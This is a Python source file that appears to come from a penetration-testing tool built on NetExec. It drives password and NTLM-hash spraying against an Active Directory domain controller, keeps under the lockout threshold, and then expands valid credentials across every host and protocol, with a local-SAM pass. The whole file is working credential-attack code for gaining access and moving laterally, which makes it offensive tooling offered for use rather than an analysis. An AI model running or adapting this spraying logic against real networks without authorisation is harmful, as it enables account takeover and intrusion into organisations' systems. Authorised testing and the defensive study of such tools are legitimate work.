"""Spray orchestration: the lockout-safe domain pass, valid-cred expansion,
and the independent local-auth pass. Builds the result matrix.

Core lockout-safety model
-------------------------
The only operations that can lock a *domain* account are *failed* domain
authentications. So:

  1. Discovery (risky): spray each unknown password/hash at ONE domain target
     only (the DC or a single domain member). One wrong guess => one bad-password
     increment per account per round. Pacing honours the policy (or fails
     closed). This confirms which domain creds are valid with minimal risk.

  2. Expansion (safe): a *confirmed-valid* domain cred authenticates
     successfully everywhere it can reach, and successful auth does not touch
     the lockout counter. So we map a valid cred across all hosts/protocols
     freely - no lockout risk.

  3. Local pass (independent): --local-auth hits each machine's local SAM, not
     the DC, so it never increments domain lockout counters. Run per host with
     its own conservative cap.
"""

from __future__ import annotations

import time
from dataclasses import dataclass, field
from typing import Callable, Optional

from .creds import CredSet, SecretStore
from .models import (
    AuthMode,
    CredKind,
    Credential,
    PasswordPolicy,
    ResultKind,
    ResultMatrix,
    SprayPlan,
    Target,
)
from .nxcconfig import NxcEnv
from .policy import parse_pass_pol, plan_domain_spray
from .runner import RunSpec, parse_attempts, run_nxc

Logger = Callable[[str], None]


def _noop(_: str) -> None:
    pass


@dataclass
class SprayOptions:
    engagement: str
    local_auth: bool = False
    domain_only: bool = False  # skip local pass
    local_only: bool = False  # skip domain pass
    domain: Optional[str] = None
    protocols: Optional[set[str]] = None  # restrict universe
    # lockout controls
    margin: int = 2
    per_account_cap: Optional[int] = None
    inter_attempt_delay: float = 0.0
    inter_round_wait: Optional[float] = None
    assume_no_lockout: bool = False
    override_threshold: Optional[int] = None
    override_window_min: Optional[int] = None
    # local controls
    local_users: list[str] = field(default_factory=list)
    local_all_users: bool = False
    local_cap: int = 5
    # timing/exec
    per_run_timeout: float = 600.0
    threads: int = 1
    jitter: Optional[str] = None
    stop_on_lockout: bool = True


class SprayManager:
    def __init__(self, env: NxcEnv, targets: dict[str, Target], creds: CredSet,
                 opts: SprayOptions, *, log: Logger = _noop,
                 sleep: Callable[[float], None] = time.sleep) -> None:
        self.env = env
        self.targets = targets
        self.creds = creds
        self.opts = opts
        self.log = log
        self.sleep = sleep
        self.pwn3d_label = env.pwn3d_label()
        self.matrix = ResultMatrix(engagement=opts.engagement)
        self._cred_ids: dict[tuple[str, str, str], str] = {}
        self._next_id = 1
        self.policy: Optional[PasswordPolicy] = None
        self.plan: Optional[SprayPlan] = None
        self.lockout_tripped = False

    # -- cred registry -----------------------------------------------------
    def _cred_id(self, username: str, secret: str, kind: CredKind) -> str:
        key = (username, secret, kind.value)
        cid = self._cred_ids.get(key)
        if cid is None:
            cid = f"C{self._next_id}"
            self._next_id += 1
            self._cred_ids[key] = cid
            self.matrix.cred_meta[cid] = {
                "username": username,
                "secret": secret,
                "kind": kind.value,
            }
        return cid

    # -- helpers -----------------------------------------------------------
    def _domain_target(self) -> Optional[str]:
        from .targets import choose_domain_target
        return choose_domain_target(self.targets)

    def _host_protocols(self, host: str) -> frozenset[str]:
        protos = self.targets[host].protocols
        if self.opts.protocols is not None:
            protos = frozenset(protos & self.opts.protocols)
        return protos

    def _record(self, cid: str, result) -> None:
        self.matrix.record(cid, result)

    # -- domain discovery --------------------------------------------------
    def _read_policy(self, dc_host: str, store: SecretStore) -> PasswordPolicy:
        if self.opts.assume_no_lockout:
            return PasswordPolicy(parsed_ok=False)
        if self.opts.override_threshold is not None:
            pol = PasswordPolicy(
                lockout_threshold=self.opts.override_threshold,
                observation_window_min=self.opts.override_window_min,
                parsed_ok=True,
                raw="(user-supplied)",
            )
            return pol
        # Query --pass-pol using the first known pair if available (needs
        # valid creds). pass-pol requires authentication; if we have no pair we
        # cannot read it and will fail closed.
        pair = self.creds.pairs[0] if self.creds.pairs else None
        if pair is None:
            self.log("No known-good credential to read --pass-pol; failing closed.")
            return PasswordPolicy(parsed_ok=False)
        uf = store.write_one(pair.username, "pp-user")
        if pair.kind is CredKind.HASH:
            spec = RunSpec(protocol="smb", target=dc_host, users_file=uf,
                           hashes_file=store.write_one(pair.secret, "pp-h"),
                           pass_pol=True, domain=self.opts.domain)
        else:
            spec = RunSpec(protocol="smb", target=dc_host, users_file=uf,
                           passwords_file=store.write_one(pair.secret, "pp-p"),
                           pass_pol=True, domain=self.opts.domain)
        out = run_nxc(self.env, spec, timeout=self.opts.per_run_timeout)
        pol = parse_pass_pol(out.stdout)
        if pol.parsed_ok:
            self.log(f"Read password policy: threshold="
                     f"{pol.lockout_threshold}, window={pol.observation_window_min}min")
        else:
            self.log("Could not parse --pass-pol output; failing closed.")
        return pol

    def _spray_secret_round(self, dc_host: str, secret: str, kind: CredKind,
                            store: SecretStore) -> None:
        """One round: one secret against all users, at the single domain target."""
        if not self.creds.users:
            return
        uf = store.write_lines(self.creds.users, "users")
        if kind is CredKind.HASH:
            spec = RunSpec(protocol="smb", target=dc_host, users_file=uf,
                           hashes_file=store.write_one(secret, "h"),
                           domain=self.opts.domain, threads=self.opts.threads,
                           jitter=self.opts.jitter, continue_on_success=True)
        else:
            spec = RunSpec(protocol="smb", target=dc_host, users_file=uf,
                           passwords_file=store.write_one(secret, "p"),
                           domain=self.opts.domain, threads=self.opts.threads,
                           jitter=self.opts.jitter, continue_on_success=True)
        out = run_nxc(self.env, spec, timeout=self.opts.per_run_timeout)
        host_is_dc = self.targets[dc_host].is_dc
        attempts = parse_attempts(out.stdout, protocol="smb", host=dc_host,
                                  auth_mode=AuthMode.DOMAIN,
                                  pwn3d_label=self.pwn3d_label,
                                  host_is_dc=host_is_dc)
        for a in attempts:
            if a.locked_out:
                self.lockout_tripped = True
            if a.kind.is_valid and a.username:
                cid = self._cred_id(a.username, secret, kind)
                self._record(cid, a)

    def run_domain_pass(self, store: SecretStore) -> None:
        dc_host = self._domain_target()
        if dc_host is None:
            self.log("No SMB/LDAP/DC target available; skipping domain pass.")
            return
        self.log(f"Domain pass: single spray target = {dc_host}"
                 f"{' (DC)' if self.targets[dc_host].is_dc else ''}")
        self.policy = self._read_policy(dc_host, store)
        self.plan = plan_domain_spray(
            self.policy,
            user_margin=self.opts.margin,
            user_cap=self.opts.per_account_cap,
            inter_attempt_delay=self.opts.inter_attempt_delay,
            inter_round_wait=self.opts.inter_round_wait,
            assume_no_lockout=self.opts.assume_no_lockout,
        )
        self.log("Spray plan: " + self.plan.reason)

        # Known pairs first (1:1), then spray material.
        self._test_pairs_domain(dc_host, store)

        secrets: list[tuple[str, CredKind]] = (
            [(p, CredKind.PASSWORD) for p in self.creds.passwords]
            + [(h, CredKind.HASH) for h in self.creds.hashes]
        )
        done_in_window = 0
        for secret, kind in secrets:
            if self.opts.stop_on_lockout and self.lockout_tripped:
                self.log("Lockout detected; stopping domain spray (fail-safe).")
                break
            if done_in_window >= self.plan.attempts_per_window:
                self.log(f"Reached {self.plan.attempts_per_window} attempt(s) this "
                         f"window; waiting {self.plan.inter_round_wait:.0f}s.")
                self.sleep(self.plan.inter_round_wait)
                done_in_window = 0
            self._spray_secret_round(dc_host, secret, kind, store)
            done_in_window += 1
            if self.plan.inter_attempt_delay:
                self.sleep(self.plan.inter_attempt_delay)

        self._expand_valid_domain_creds(store)

    def _test_pairs_domain(self, dc_host: str, store: SecretStore) -> None:
        if not self.creds.pairs:
            return
        host_is_dc = self.targets[dc_host].is_dc
        for pair in self.creds.pairs:
            if self.opts.stop_on_lockout and self.lockout_tripped:
                break
            uf = store.write_one(pair.username, "pu")
            if pair.kind is CredKind.HASH:
                spec = RunSpec(protocol="smb", target=dc_host, users_file=uf,
                               hashes_file=store.write_one(pair.secret, "ph"),
                               domain=self.opts.domain, threads=self.opts.threads)
            else:
                spec = RunSpec(protocol="smb", target=dc_host, users_file=uf,
                               passwords_file=store.write_one(pair.secret, "pp"),
                               domain=self.opts.domain, threads=self.opts.threads)
            out = run_nxc(self.env, spec, timeout=self.opts.per_run_timeout)
            for a in parse_attempts(out.stdout, protocol="smb", host=dc_host,
                                    auth_mode=AuthMode.DOMAIN,
                                    pwn3d_label=self.pwn3d_label,
                                    host_is_dc=host_is_dc):
                if a.locked_out:
                    self.lockout_tripped = True
                if a.kind.is_valid and a.username:
                    cid = self._cred_id(a.username, pair.secret, pair.kind)
                    self._record(cid, a)

    def _valid_domain_creds(self) -> list[tuple[str, str, CredKind]]:
        out: list[tuple[str, str, CredKind]] = []
        for cid, meta in self.matrix.cred_meta.items():
            # valid via domain somewhere?
            valid = any(
                cell.kind.is_valid and cell.kind not in
                (ResultKind.LOCAL_VALID, ResultKind.LOCAL_ADMIN)
                for host in self.matrix.cells.get(cid, {}).values()
                for cell in host.values()
            )
            if valid:
                out.append((meta["username"], meta["secret"],
                            CredKind(meta["kind"])))
        return out

    def _expand_valid_domain_creds(self, store: SecretStore) -> None:
        valid = self._valid_domain_creds()
        if not valid:
            return
        self.log(f"Expanding {len(valid)} confirmed domain cred(s) across hosts "
                 "(safe: successful auth doesn't lock accounts).")
        for host, t in self.targets.items():
            for proto in sorted(self._host_protocols(host)):
                self._test_creds_on(host, proto, AuthMode.DOMAIN, valid, store)

    # -- local pass --------------------------------------------------------
    def run_local_pass(self, store: SecretStore) -> None:
        local_users = self._local_usernames()
        if not local_users:
            self.log("No local usernames to try; skipping local pass.")
            return
        self.log(f"Local pass (--local-auth): {len(local_users)} local user(s) "
                 "against each host's SAM - does not touch domain lockout.")
        # Build the cred list: every spray secret paired with every local user,
        # but bounded by local_cap per (host). We test per host with aligned
        # no-bruteforce lists capped at local_cap secrets per user.
        secrets: list[tuple[str, CredKind]] = (
            [(p, CredKind.PASSWORD) for p in self.creds.passwords]
            + [(h, CredKind.HASH) for h in self.creds.hashes]
        )
        for host in self.targets:
            protos = self._host_protocols(host)
            # local auth is meaningful on smb/winrm/rdp/mssql/ssh/wmi/vnc/ftp
            for proto in sorted(protos):
                self._local_spray_host(host, proto, local_users, secrets, store)
        # Known local pairs
        if self.creds.pairs:
            pairs = [(p.username, p.secret, p.kind) for p in self.creds.pairs]
            for host in self.targets:
                for proto in sorted(self._host_protocols(host)):
                    self._test_creds_on(host, proto, AuthMode.LOCAL, pairs, store)

    def _local_usernames(self) -> list[str]:
        users: list[str] = ["Administrator"]
        for u in self.opts.local_users:
            if u not in users:
                users.append(u)
        if self.opts.local_all_users:
            for u in self.creds.users:
                if u not in users:
                    users.append(u)
        return users

    def _local_spray_host(self, host: str, proto: str, local_users: list[str],
                          secrets: list[tuple[str, CredKind]],
                          store: SecretStore) -> None:
        capped = secrets[: self.opts.local_cap]
        host_is_dc = self.targets[host].is_dc
        for user in local_users:
            creds = [(user, s, k) for s, k in capped]
            self._test_creds_on(host, proto, AuthMode.LOCAL, creds, store,
                                host_is_dc=host_is_dc)

    # -- shared tester -----------------------------------------------------
    def _test_creds_on(self, host: str, proto: str, auth_mode: AuthMode,
                       creds: list[tuple[str, str, CredKind]],
                       store: SecretStore, *, host_is_dc: Optional[bool] = None
                       ) -> None:
        """Test a set of (user, secret, kind) 1:1 against host+proto.

        Splits into password-creds and hash-creds (different nxc flags) and
        runs with --no-bruteforce so users and secrets align line-for-line.
        """
        if host_is_dc is None:
            host_is_dc = self.targets[host].is_dc
        pw = [(u, s) for (u, s, k) in creds if k is CredKind.PASSWORD]
        hsh = [(u, s) for (u, s, k) in creds if k is CredKind.HASH]
        local = auth_mode is AuthMode.LOCAL

        for group, kind in ((pw, CredKind.PASSWORD), (hsh, CredKind.HASH)):
            if not group:
                continue
            users = [u for u, _ in group]
            secrets = [s for _, s in group]
            uf = store.write_lines(users, "eu")
            if kind is CredKind.HASH:
                spec = RunSpec(protocol=proto, target=host, users_file=uf,
                               hashes_file=store.write_lines(secrets, "eh"),
                               local_auth=local, no_bruteforce=True,
                               domain=None if local else self.opts.domain,
                               threads=self.opts.threads,
                               continue_on_success=True)
            else:
                spec = RunSpec(protocol=proto, target=host, users_file=uf,
                               passwords_file=store.write_lines(secrets, "ep"),
                               local_auth=local, no_bruteforce=True,
                               domain=None if local else self.opts.domain,
                               threads=self.opts.threads,
                               continue_on_success=True)
            out = run_nxc(self.env, spec, timeout=self.opts.per_run_timeout)
            for a in parse_attempts(out.stdout, protocol=proto, host=host,
                                    auth_mode=auth_mode,
                                    pwn3d_label=self.pwn3d_label,
                                    host_is_dc=host_is_dc):
                if a.locked_out:
                    self.lockout_tripped = True
                if a.kind.is_valid and a.username:
                    cid = self._cred_id(a.username, _match_secret(a.username, group),
                                        kind)
                    self._record(cid, a)

    # -- driver ------------------------------------------------------------
    def run(self) -> ResultMatrix:
        with self.env.use_workspace(self.opts.engagement):
            with SecretStore() as store:
                if not self.opts.local_only:
                    self.run_domain_pass(store)
                if self.opts.local_auth or self.opts.local_only:
                    if not self.opts.domain_only:
                        self.run_local_pass(store)
        return self.matrix


def _match_secret(username: str, group: list[tuple[str, str]]) -> str:
    for u, s in group:
        if u == username:
            return s
    return group[0][1] if group else ""
